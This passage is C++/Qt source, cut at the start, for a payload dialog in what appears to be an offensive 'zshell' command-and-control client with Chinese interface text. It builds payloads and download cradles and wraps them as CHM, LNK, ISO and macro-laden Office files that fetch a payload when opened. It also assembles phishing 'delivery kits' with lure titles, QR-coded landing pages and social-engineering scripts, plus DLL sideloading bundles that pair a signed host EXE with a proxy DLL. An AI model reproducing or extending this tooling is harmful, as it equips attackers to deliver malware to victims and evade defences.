                                   if (it.value().isString() && !it.value().toString().isEmpty()) {
                                       cmd = it.value().toString();
                                       break;
                                   }
                               }
                           }
                       }
                       if (cmd.isEmpty()) cmd = obj.value(QStringLiteral("download_url")).toString();
                       if (cmd.isEmpty()) cmd = obj.value(QStringLiteral("code")).toString();
                       if (cmd.isEmpty()) {
                           self->showErrorBanner(tr("响应中未包含可用的下载指令"));
                           return;
                       }
                       self->m_cradleEdit->setPlainText(cmd);
                   });
}

void PayloadDialog::copyCradle() {
    const QString txt = m_cradleEdit->toPlainText();
    if (!txt.isEmpty() && QApplication::clipboard()) {
        QApplication::clipboard()->setText(txt);
    }
}

void PayloadDialog::downloadCurrentBuild() {
    if (!m_api || m_lastBuildId.isEmpty()) return;
    const QString defaultName = m_filenameEdit->text().trimmed().isEmpty()
        ? QStringLiteral("zshell-payload.%1").arg(payloadFormat())
        : m_filenameEdit->text().trimmed();
    const QString savePath = QFileDialog::getSaveFileName(this, tr("保存载荷文件"), defaultName);
    if (savePath.isEmpty()) return;

    QPointer<PayloadDialog> self(this);
    m_api->get(QStringLiteral("/generate/builds/%1/download").arg(QString::fromLatin1(QUrl::toPercentEncoding(m_lastBuildId))),
               [self, savePath](const QByteArray& body, int status, const QString& err) {
                   if (!self) return;
                   if (status < 200 || status >= 300 || !err.isEmpty()) {
                       const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                       self->showErrorBanner(tr("下载载荷失败：%1").arg(detail));
                       return;
                   }
                   QFile file(savePath);
                   if (!file.open(QIODevice::WriteOnly)) {
                       self->showErrorBanner(tr("写入文件失败：%1").arg(file.errorString()));
                       return;
                   }
                   file.write(body);
                   self->m_buildStatusLabel->setText(tr("状态：已保存到 %1").arg(savePath));
               });
}

// ---- Delivery kit tab ----------------------------------------------------

void PayloadDialog::setDeliveryKitPayload(const QByteArray& payload) {
    m_kitPayloadBytes = payload;
    m_kitPayloadFromBuild = false;
    if (m_kitStatusLabel && !m_kitZip.isEmpty()) {
        m_kitStatusLabel->setText(tr("载荷已更新：%1 字节（请重新生成素材包）").arg(payload.size()));
    }
}

QByteArray PayloadDialog::deliveryKitPayload() const { return m_kitPayloadBytes; }

QByteArray PayloadDialog::deliveryKitZip() const { return m_kitZip; }

QByteArray PayloadDialog::chmArchive() const {
    return m_deliveryFormat == QLatin1String("chm") ? m_deliveryBytes : QByteArray{};
}

QByteArray PayloadDialog::deliveryOutput() const { return m_deliveryBytes; }

QString PayloadDialog::deliveryOutputName() const { return m_deliveryFilename; }

QString PayloadDialog::deliveryOutputMime() const { return m_deliveryMime; }

QString PayloadDialog::deliveryFormat() const {
    return m_kitFormatCombo ? m_kitFormatCombo->currentText().toLower() : QString{};
}

void PayloadDialog::setDeliveryFormat(const QString& format) {
    if (!m_kitFormatCombo) return;
    const QString wanted = format.trimmed().toLower();
    const int idx = m_kitFormatCombo->findText(wanted, Qt::MatchFixedString);
    if (idx >= 0) m_kitFormatCombo->setCurrentIndex(idx);
}

QString PayloadDialog::deliveryKitQrSvg() const { return m_kitQrSvg; }

void PayloadDialog::setKitStatus(const QString& text) {
    if (m_kitStatusLabel) m_kitStatusLabel->setText(text);
}

bool PayloadDialog::renderKitQrPreview(const QString& svg) {
    if (!m_kitQrPreview) return false;
    QSvgRenderer renderer(svg.toUtf8());
    if (!renderer.isValid()) return false;
    QPixmap pix(160, 160);
    pix.fill(Qt::white);
    QPainter painter(&pix);
    painter.setRenderHint(QPainter::Antialiasing, false);
    renderer.render(&painter, QRectF(4, 4, 152, 152));
    painter.end();
    m_kitQrPreview->setPixmap(pix);
    return true;
}

void PayloadDialog::chooseDeliveryKitPayload() {
    const QString path = QFileDialog::getOpenFileName(this, tr("选择载荷文件"), QString(),
                                                      tr("所有文件 (*.*)"));
    if (path.isEmpty()) return;
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly)) {
        showErrorBanner(tr("读取载荷文件失败：%1").arg(file.errorString()));
        return;
    }
    const QByteArray data = file.read(64 * 1024 * 1024 + 1);
    if (data.size() > 64 * 1024 * 1024) {
        showErrorBanner(tr("载荷文件超过 64 MiB 上限"));
        return;
    }
    m_kitPayloadBytes = data;
    m_kitPayloadFromBuild = false;
    if (m_kitPayloadNameEdit && m_kitPayloadNameEdit->text().trimmed().isEmpty()) {
        m_kitPayloadNameEdit->setText(QFileInfo(path).fileName());
    }
    setKitStatus(tr("已选择载荷：%1（%2 字节）").arg(QFileInfo(path).fileName()).arg(data.size()));
}

void PayloadDialog::requestBuildPayload(const QString& continuation) {
    if (!m_api || m_lastBuildId.isEmpty() || !m_lastBuildReady || m_fetchingBuildPayload) return;
    const QString buildId = m_lastBuildId;
    m_fetchingBuildPayload = true;
    m_autoPayloadContinuation = continuation;
    if (continuation == QLatin1String("kit") && m_kitGenerateBtn) m_kitGenerateBtn->setEnabled(false);
    if (continuation.startsWith(QLatin1String("export:"))) {
        if (m_kitExportBtn) m_kitExportBtn->setEnabled(false);
        if (m_kitExportSaveBtn) m_kitExportSaveBtn->setEnabled(false);
    }
    QPointer<PayloadDialog> self(this);
    m_api->get(QStringLiteral("/generate/builds/%1/download").arg(QString::fromLatin1(QUrl::toPercentEncoding(buildId))),
               [self, buildId, continuation](const QByteArray& body, int status, const QString& err) {
                   if (!self) return;
                   self->m_fetchingBuildPayload = false;
                   self->m_autoPayloadContinuation.clear();
                   if (self->m_kitGenerateBtn) self->m_kitGenerateBtn->setEnabled(true);
                   if (self->m_kitExportBtn) self->m_kitExportBtn->setEnabled(true);
                   if (self->m_lastBuildId != buildId) {
                       // A newer build was submitted while this artifact was in flight;
                       // never feed a stale artifact into the kit or wrapper export.
                       return;
                   }
                   if (status < 200 || status >= 300 || !err.isEmpty() || body.isEmpty()) {
                       const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                       self->setKitStatus(tr("复用构建产物失败：%1").arg(detail));
                       self->showErrorBanner(tr("复用构建产物 %1 失败：%2").arg(buildId, detail));
                       return;
                   }
                   if (body.size() > 64 * 1024 * 1024) {
                       self->setKitStatus(tr("构建产物超过 64 MiB 上限"));
                       self->showErrorBanner(tr("构建产物超过 64 MiB 上限"));
                       return;
                   }
                   self->m_kitPayloadBytes = body;
                   self->m_kitPayloadFromBuild = true;
                   if (self->m_kitPayloadNameEdit) {
                       const QString current = self->m_kitPayloadNameEdit->text().trimmed();
                       if (current.isEmpty() || current == self->m_kitAutoPayloadName) {
                           self->m_kitAutoPayloadName = self->m_lastBuildName;
                           self->m_kitPayloadNameEdit->setText(self->m_lastBuildName);
                       }
                   }
                   self->setKitStatus(tr("已复用构建产物 %1：%2 字节（载荷文件名 %3）")
                                          .arg(buildId).arg(body.size()).arg(self->m_lastBuildName));
                   if (continuation == QLatin1String("kit")) {
                       self->generateDeliveryKit();
                   } else if (continuation.startsWith(QLatin1String("export:"))) {
                       self->setDeliveryFormat(continuation.mid(7));
                       self->exportDelivery();
                   }
               });
}

void PayloadDialog::useRecentBuildPayload() {
    if (!m_api) return;
    if (m_fetchingBuildPayload) {
        setKitStatus(tr("正在获取最近构建产物..."));
        return;
    }
    if (m_lastBuildId.isEmpty() || !m_lastBuildReady) {
        const QString msg = (!m_lastBuildId.isEmpty() && !m_lastBuildReady)
            ? tr("最近一次构建尚未完成，请等待构建完成后重试")
            : tr("尚无已完成的构建产物，请先在“构建载荷”页完成一次构建");
        setKitStatus(msg);
        showErrorBanner(msg);
        return;
    }
    clearErrorBanner();
    setKitStatus(tr("正在获取构建产物 %1...").arg(m_lastBuildId));
    requestBuildPayload(QStringLiteral("fill"));
}

void PayloadDialog::generateDeliveryKit() {
    if (!m_api) return;
    if (m_kitPayloadBytes.isEmpty()) {
        if (m_fetchingBuildPayload) {
            setKitStatus(tr("正在获取最近构建产物..."));
            return;
        }
        if (m_lastBuildReady && !m_lastBuildId.isEmpty()) {
            clearErrorBanner();
            requestBuildPayload(QStringLiteral("kit"));
            return;
        }
        const QString msg = (!m_lastBuildId.isEmpty() && !m_lastBuildReady)
            ? tr("最近一次构建尚未完成，请等待构建完成后重试")
            : tr("请先通过“选择载荷文件...”指定载荷，或先在上方完成一次载荷构建");
        setKitStatus(msg);
        showErrorBanner(msg);
        return;
    }
    clearErrorBanner();
    QJsonObject body;
    body.insert(QStringLiteral("title"), m_kitTitleEdit->text().trimmed());
    body.insert(QStringLiteral("theme"), m_kitThemeCombo->currentText());
    body.insert(QStringLiteral("payload_name"), m_kitPayloadNameEdit->text().trimmed());
    body.insert(QStringLiteral("payload_b64"), QString::fromLatin1(m_kitPayloadBytes.toBase64()));
    body.insert(QStringLiteral("landing_url"), m_kitLandingEdit->text().trimmed());
    body.insert(QStringLiteral("shortcut_name"), m_kitShortcutEdit->text().trimmed());
    const QString talk = m_kitTalkEdit->toPlainText();
    if (!talk.trimmed().isEmpty()) body.insert(QStringLiteral("talk_script"), talk);

    m_kitGenerateBtn->setEnabled(false);
    m_kitSaveBtn->setEnabled(false);
    setKitStatus(tr("正在生成素材包..."));
    QPointer<PayloadDialog> self(this);
    m_api->postJson(QStringLiteral("/api/payloads/delivery-kit"), body,
                    [self](const QByteArray& resp, int status, const QString& err) {
                        if (!self) return;
                        self->m_kitGenerateBtn->setEnabled(true);
                        if (status < 200 || status >= 300 || !err.isEmpty()) {
                            const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                            self->setKitStatus(tr("生成素材包失败：%1").arg(detail));
                            self->showErrorBanner(tr("生成素材包失败：%1").arg(detail));
                            return;
                        }
                        bool ok = false;
                        const QJsonObject obj = unwrapJson(resp, &ok);
                        if (!ok) {
                            self->setKitStatus(tr("解析素材包响应失败"));
                            return;
                        }
                        const QByteArray zip = QByteArray::fromBase64(obj.value(QStringLiteral("data")).toString().toLatin1());
                        if (zip.isEmpty()) {
                            self->setKitStatus(tr("素材包响应为空"));
                            return;
                        }
                        self->m_kitZip = zip;
                        self->m_kitFilename = obj.value(QStringLiteral("filename")).toString();
                        if (self->m_kitFilename.isEmpty()) self->m_kitFilename = QStringLiteral("delivery-kit.zip");
                        if (self->m_kitSaveBtn) self->m_kitSaveBtn->setEnabled(true);
                        const int memberCount = obj.value(QStringLiteral("members")).toArray().size();
                        self->setKitStatus(tr("已生成 %1（%2 字节，%3 个清单成员）")
                                               .arg(self->m_kitFilename).arg(zip.size()).arg(memberCount));
                        const QString svg = obj.value(QStringLiteral("qr_svg")).toString();
                        if (!svg.isEmpty()) {
                            self->m_kitQrSvg = svg;
                            self->renderKitQrPreview(svg);
                        } else if (self->m_kitQrPreview) {
                            self->m_kitQrPreview->clear();
                            self->m_kitQrPreview->setText(tr("未提供落地页"));
                        }
                    });
}

void PayloadDialog::saveDeliveryKit() {
    if (m_kitZip.isEmpty()) return;
    const QString savePath = QFileDialog::getSaveFileName(this, tr("保存投递素材包"), m_kitFilename);
    if (savePath.isEmpty()) return;
    QFile file(savePath);
    if (!file.open(QIODevice::WriteOnly)) {
        showErrorBanner(tr("写入素材包失败：%1").arg(file.errorString()));
        return;
    }
    file.write(m_kitZip);
    setKitStatus(tr("素材包已保存到 %1（%2 字节）").arg(savePath).arg(m_kitZip.size()));
}

namespace {

QString defaultDeliveryName(const QString& format) {
    if (format == QLatin1String("chm")) return QStringLiteral("help.chm");
    if (format == QLatin1String("lnk")) return QStringLiteral("shortcut.lnk");
    if (format == QLatin1String("iso")) return QStringLiteral("drop.iso");
    if (format == QLatin1String("zip")) return QStringLiteral("Report.zip");
    if (format == QLatin1String("docm")) return QStringLiteral("document.docm");
    if (format == QLatin1String("xlsm")) return QStringLiteral("workbook.xlsm");
    return QStringLiteral("Q3.iso");
}

} // namespace

void PayloadDialog::exportDelivery() {
    if (!m_api) return;
    const QString fmt = deliveryFormat();
    if (fmt.isEmpty()) return;
    QJsonObject body;
    body.insert(QStringLiteral("format"), fmt);
    const bool isMacro = fmt == QLatin1String("docm") || fmt == QLatin1String("xlsm");
    if (isMacro) {
        // Macro documents download the payload from a URL on open; they do
        // not embed the payload bytes.
        const QString url = macroUrl();
        if (url.isEmpty()) {
            showErrorBanner(tr("宏格式需要填写载荷下载 URL"));
            return;
        }
        body.insert(QStringLiteral("url"), url);
        body.insert(QStringLiteral("filename"), m_kitPayloadNameEdit->text().trimmed());
        const QString title = m_kitTitleEdit->text().trimmed();
        if (!title.isEmpty()) body.insert(QStringLiteral("title"), title);
    } else if (fmt == QLatin1String("lnk")) {
        // The LNK builder takes a command line, not payload bytes: cmd.exe /c <command>.
        const QString command = m_kitLnkCommandEdit ? m_kitLnkCommandEdit->text().trimmed() : QString{};
        if (command.isEmpty()) {
            showErrorBanner(tr("LNK 格式需要填写 LNK 命令（如 cmd.exe /c calc.exe）"));
            return;
        }
        body.insert(QStringLiteral("command"), command);
    } else {
        if (m_kitPayloadBytes.isEmpty()) {
            if (m_fetchingBuildPayload) {
                setKitStatus(tr("正在获取最近构建产物..."));
                return;
            }
            if (m_lastBuildReady && !m_lastBuildId.isEmpty()) {
                clearErrorBanner();
                if (m_kitExportSaveBtn) m_kitExportSaveBtn->setEnabled(false);
                requestBuildPayload(QStringLiteral("export:") + fmt);
                return;
            }
            const QString msg = (!m_lastBuildId.isEmpty() && !m_lastBuildReady)
                ? tr("最近一次构建尚未完成，请等待构建完成后重试")
                : tr("请先通过“选择载荷文件...”指定要封装的载荷，或先在上方完成一次载荷构建");
            setKitStatus(msg);
            showErrorBanner(msg);
            return;
        }
        body.insert(QStringLiteral("filename"), m_kitPayloadNameEdit->text().trimmed());
        body.insert(QStringLiteral("data_b64"), QString::fromLatin1(m_kitPayloadBytes.toBase64()));
    }
    clearErrorBanner();
    const quint64 gen = ++m_exportGen;
    if (m_kitExportBtn) m_kitExportBtn->setEnabled(false);
    if (m_kitExportSaveBtn) m_kitExportSaveBtn->setEnabled(false);
    setKitStatus(tr("正在生成 %1...").arg(fmt.toUpper()));
    QPointer<PayloadDialog> self(this);
    m_api->postJson(QStringLiteral("/generate/delivery"), body,
                    [self, fmt, gen](const QByteArray& resp, int status, const QString& err) {
                        if (!self || self->m_exportGen != gen) return;
                        if (self->m_kitExportBtn) self->m_kitExportBtn->setEnabled(true);
                        if (status < 200 || status >= 300 || !err.isEmpty()) {
                            const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                            self->setKitStatus(tr("生成 %1 失败：%2").arg(fmt.toUpper(), detail));
                            self->showErrorBanner(tr("生成 %1 失败：%2").arg(fmt.toUpper(), detail));
                            return;
                        }
                        bool ok = false;
                        const QJsonObject obj = unwrapJson(resp, &ok);
                        if (!ok) {
                            self->setKitStatus(tr("解析 %1 响应失败").arg(fmt.toUpper()));
                            return;
                        }
                        const QByteArray out = QByteArray::fromBase64(obj.value(QStringLiteral("data")).toString().toLatin1());
                        if (out.isEmpty()) {
                            self->setKitStatus(tr("%1 响应为空").arg(fmt.toUpper()));
                            return;
                        }
                        self->m_deliveryBytes = out;
                        self->m_deliveryFormat = fmt;
                        self->m_deliveryFilename = obj.value(QStringLiteral("filename")).toString();
                        if (self->m_deliveryFilename.isEmpty()) self->m_deliveryFilename = defaultDeliveryName(fmt);
                        self->m_deliveryMime = obj.value(QStringLiteral("mime")).toString();
                        if (self->m_kitExportSaveBtn) self->m_kitExportSaveBtn->setEnabled(true);
                        self->setKitStatus(tr("已生成 %1（%2 字节），点击“保存封装”写盘").arg(self->m_deliveryFilename).arg(out.size()));
                    });
}

void PayloadDialog::exportChm() {
    setDeliveryFormat(QStringLiteral("chm"));
    exportDelivery();
}

void PayloadDialog::saveDelivery() {
    if (m_deliveryBytes.isEmpty()) return;
    const QString savePath = QFileDialog::getSaveFileName(this, tr("保存封装文件"), m_deliveryFilename);
    if (savePath.isEmpty()) return;
    QFile out(savePath);
    if (!out.open(QIODevice::WriteOnly)) {
        showErrorBanner(tr("写入封装失败：%1").arg(out.errorString()));
        return;
    }
    out.write(m_deliveryBytes);
    setKitStatus(tr("封装已保存到 %1（%2 字节）").arg(savePath).arg(m_deliveryBytes.size()));
}

void PayloadDialog::saveChm() { saveDelivery(); }

void PayloadDialog::refreshLandingQR() {
    if (!m_api) return;
    const QString landing = m_kitLandingEdit->text().trimmed();
    if (landing.isEmpty()) {
        showErrorBanner(tr("请先填写落地页 URL"));
        return;
    }
    QUrlQuery q;
    q.addQueryItem(QStringLiteral("url"), landing);
    q.addQueryItem(QStringLiteral("format"), QStringLiteral("svg"));
    const QString path = QStringLiteral("/api/payloads/qr?") + q.toString(QUrl::FullyEncoded).replace(QLatin1Char('+'), QStringLiteral("%2B"));
    QPointer<PayloadDialog> self(this);
    m_api->get(path, [self](const QByteArray& body, int status, const QString& err) {
        if (!self) return;
        if (status < 200 || status >= 300 || !err.isEmpty()) {
            const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
            self->showErrorBanner(tr("获取二维码失败：%1").arg(detail));
            return;
        }
        self->m_kitQrSvg = QString::fromUtf8(body);
        if (self->renderKitQrPreview(self->m_kitQrSvg)) {
            self->setKitStatus(tr("二维码已刷新（%1 字节 SVG）").arg(body.size()));
        } else {
            self->setKitStatus(tr("二维码 SVG 无法预览"));
        }
    });
}

// ---- Sideload tab --------------------------------------------------------

QByteArray PayloadDialog::sideloadBundle() const { return m_sideloadZip; }

QString PayloadDialog::sideloadBundleName() const { return m_sideloadFilename; }

QJsonObject PayloadDialog::sideloadInfo() const { return m_sideloadInfo; }

void PayloadDialog::setSideloadPair(const QByteArray& hostExe, const QByteArray& proxyDll) {
    m_sideloadHostBytes = hostExe;
    m_sideloadProxyBytes = proxyDll;
    if (m_sideloadHostEdit) {
        m_sideloadHostEdit->setText(hostExe.isEmpty() ? QString() : tr("%1 字节（已注入）").arg(hostExe.size()));
    }
    if (m_sideloadDllEdit) {
        m_sideloadDllEdit->setText(proxyDll.isEmpty() ? QString() : tr("%1 字节（已注入）").arg(proxyDll.size()));
    }
    if (m_sideloadStatusLabel && (!m_sideloadZip.isEmpty() || !hostExe.isEmpty() || !proxyDll.isEmpty())) {
        m_sideloadStatusLabel->setText(tr("宿主 %1 字节 / 代理 %2 字节（请重新生成素材包）")
                                           .arg(hostExe.size()).arg(proxyDll.size()));
    }
}

void PayloadDialog::chooseSideloadHost() {
    const QString path = QFileDialog::getOpenFileName(this, tr("选择带签名的宿主 EXE"), QString(),
                                                      tr("可执行文件 (*.exe);;所有文件 (*.*)"));
    if (path.isEmpty()) return;
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly)) {
        showErrorBanner(tr("读取宿主 EXE 失败：%1").arg(file.errorString()));
        return;
    }
    const QByteArray data = file.read(64 * 1024 * 1024 + 1);
    if (data.isEmpty() || data.size() > 64 * 1024 * 1024) {
        showErrorBanner(data.isEmpty() ? tr("宿主 EXE 为空") : tr("宿主 EXE 超过 64 MiB 上限"));
        return;
    }
    m_sideloadHostBytes = data;
    if (m_sideloadHostEdit) {
        m_sideloadHostEdit->setText(QStringLiteral("%1 (%2 字节)").arg(QFileInfo(path).fileName()).arg(data.size()));
    }
    if (m_sideloadStatusLabel) {
        m_sideloadStatusLabel->setText(tr("已选择宿主：%1（%2 字节）").arg(QFileInfo(path).fileName()).arg(data.size()));
    }
}

void PayloadDialog::chooseSideloadProxy() {
    const QString path = QFileDialog::getOpenFileName(this, tr("选择代理 DLL"), QString(),
                                                      tr("动态链接库 (*.dll);;所有文件 (*.*)"));
    if (path.isEmpty()) return;
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly)) {
        showErrorBanner(tr("读取代理 DLL 失败：%1").arg(file.errorString()));
        return;
    }
    const QByteArray data = file.read(64 * 1024 * 1024 + 1);
    if (data.isEmpty() || data.size() > 64 * 1024 * 1024) {
        showErrorBanner(data.isEmpty() ? tr("代理 DLL 为空") : tr("代理 DLL 超过 64 MiB 上限"));
        return;
    }
    m_sideloadProxyBytes = data;
    if (m_sideloadDllEdit) {
        m_sideloadDllEdit->setText(QStringLiteral("%1 (%2 字节)").arg(QFileInfo(path).fileName()).arg(data.size()));
    }
    if (m_sideloadStatusLabel) {
        m_sideloadStatusLabel->setText(tr("已选择代理 DLL：%1（%2 字节）").arg(QFileInfo(path).fileName()).arg(data.size()));
    }
}

void PayloadDialog::generateSideload() {
    if (!m_api) return;
    if (m_sideloadHostBytes.isEmpty() || m_sideloadProxyBytes.isEmpty()) {
        showErrorBanner(tr("请先分别通过“选择宿主 EXE...”和“选择代理 DLL...”指定两个文件"));
        return;
    }
    clearErrorBanner();
    QJsonObject body;
    body.insert(QStringLiteral("host_b64"), QString::fromLatin1(m_sideloadHostBytes.toBase64()));
    body.insert(QStringLiteral("proxy_b64"), QString::fromLatin1(m_sideloadProxyBytes.toBase64()));
    const QString dllName = m_sideloadProxyNameEdit ? m_sideloadProxyNameEdit->text().trimmed() : QString();
    if (!dllName.isEmpty()) body.insert(QStringLiteral("dll_name"), dllName);
    body.insert(QStringLiteral("host_name"), QStringLiteral("host.exe"));

    m_sideloadGenerateBtn->setEnabled(false);
    m_sideloadSaveBtn->setEnabled(false);
    if (m_sideloadStatusLabel) m_sideloadStatusLabel->setText(tr("正在校验 PE 并生成白加黑素材包..."));
    QPointer<PayloadDialog> self(this);
    m_api->postJson(QStringLiteral("/api/payloads/sideload"), body,
                    [self](const QByteArray& resp, int status, const QString& err) {
                        if (!self) return;
                        self->m_sideloadGenerateBtn->setEnabled(true);
                        if (status < 200 || status >= 300 || !err.isEmpty()) {
                            const QString detail = err.isEmpty() ? QStringLiteral("HTTP %1").arg(status) : err;
                            if (self->m_sideloadStatusLabel) self->m_sideloadStatusLabel->setText(tr("生成白加黑素材包失败：%1").arg(detail));
                            self->showErrorBanner(tr("生成白加黑素材包失败：%1").arg(detail));
                            return;
                        }
                        bool ok = false;
                        const QJsonObject obj = unwrapJson(resp, &ok);
                        if (!ok) {
                            if (self->m_sideloadStatusLabel) self->m_sideloadStatusLabel->setText(tr("解析白加黑响应失败"));
                            return;
                        }
                        const QByteArray zip = QByteArray::fromBase64(obj.value(QStringLiteral("data")).toString().toLatin1());
                        if (zip.isEmpty()) {
                            if (self->m_sideloadStatusLabel) self->m_sideloadStatusLabel->setText(tr("白加黑响应为空"));
                            return;
                        }
                        self->m_sideloadZip = zip;
                        self->m_sideloadFilename = obj.value(QStringLiteral("bundle_name")).toString();
                        if (self->m_sideloadFilename.isEmpty()) self->m_sideloadFilename = QStringLiteral("sideload.zip");
                        self->m_sideloadInfo = obj.value(QStringLiteral("sideload")).toObject();
                        if (self->m_sideloadSaveBtn) self->m_sideloadSaveBtn->setEnabled(true);
                        const QString hostArch = self->m_sideloadInfo.value(QStringLiteral("host_arch")).toString();
                        const QString dll = self->m_sideloadInfo.value(QStringLiteral("dll_name")).toString();
                        if (self->m_sideloadStatusLabel) {
                            self->m_sideloadStatusLabel->setText(tr("已生成 %1（%2 字节，宿主架构 %3，代理 DLL 名 %4）")
                                                                     .arg(self->m_sideloadFilename).arg(zip.size()).arg(hostArch, dll));
                        }
                    });
}

void PayloadDialog::saveSideload() {
    if (m_sideloadZip.isEmpty()) return;
    const QString savePath = QFileDialog::getSaveFileName(this, tr("保存白加黑素材包"), m_sideloadFilename);
    if (savePath.isEmpty()) return;
    QFile file(savePath);
    if (!file.open(QIODevice::WriteOnly)) {
        showErrorBanner(tr("写入白加黑素材包失败：%1").arg(file.errorString()));
        return;
    }
    file.write(m_sideloadZip);
    if (m_sideloadStatusLabel) {
        m_sideloadStatusLabel->setText(tr("白加黑素材包已保存到 %1（%2 字节）").arg(savePath).arg(m_sideloadZip.size()));
    }
}

void PayloadDialog::showErrorBanner(const QString& message) {
    if (!m_errorBanner || !m_errorLabel) return;
    m_errorLabel->setText(message);
    m_errorBanner->show();
}

void PayloadDialog::clearErrorBanner() {
    if (!m_errorBanner) return;
    m_errorBanner->hide();
    if (m_errorLabel) m_errorLabel->clear();
}

} // namespace zshell::ui
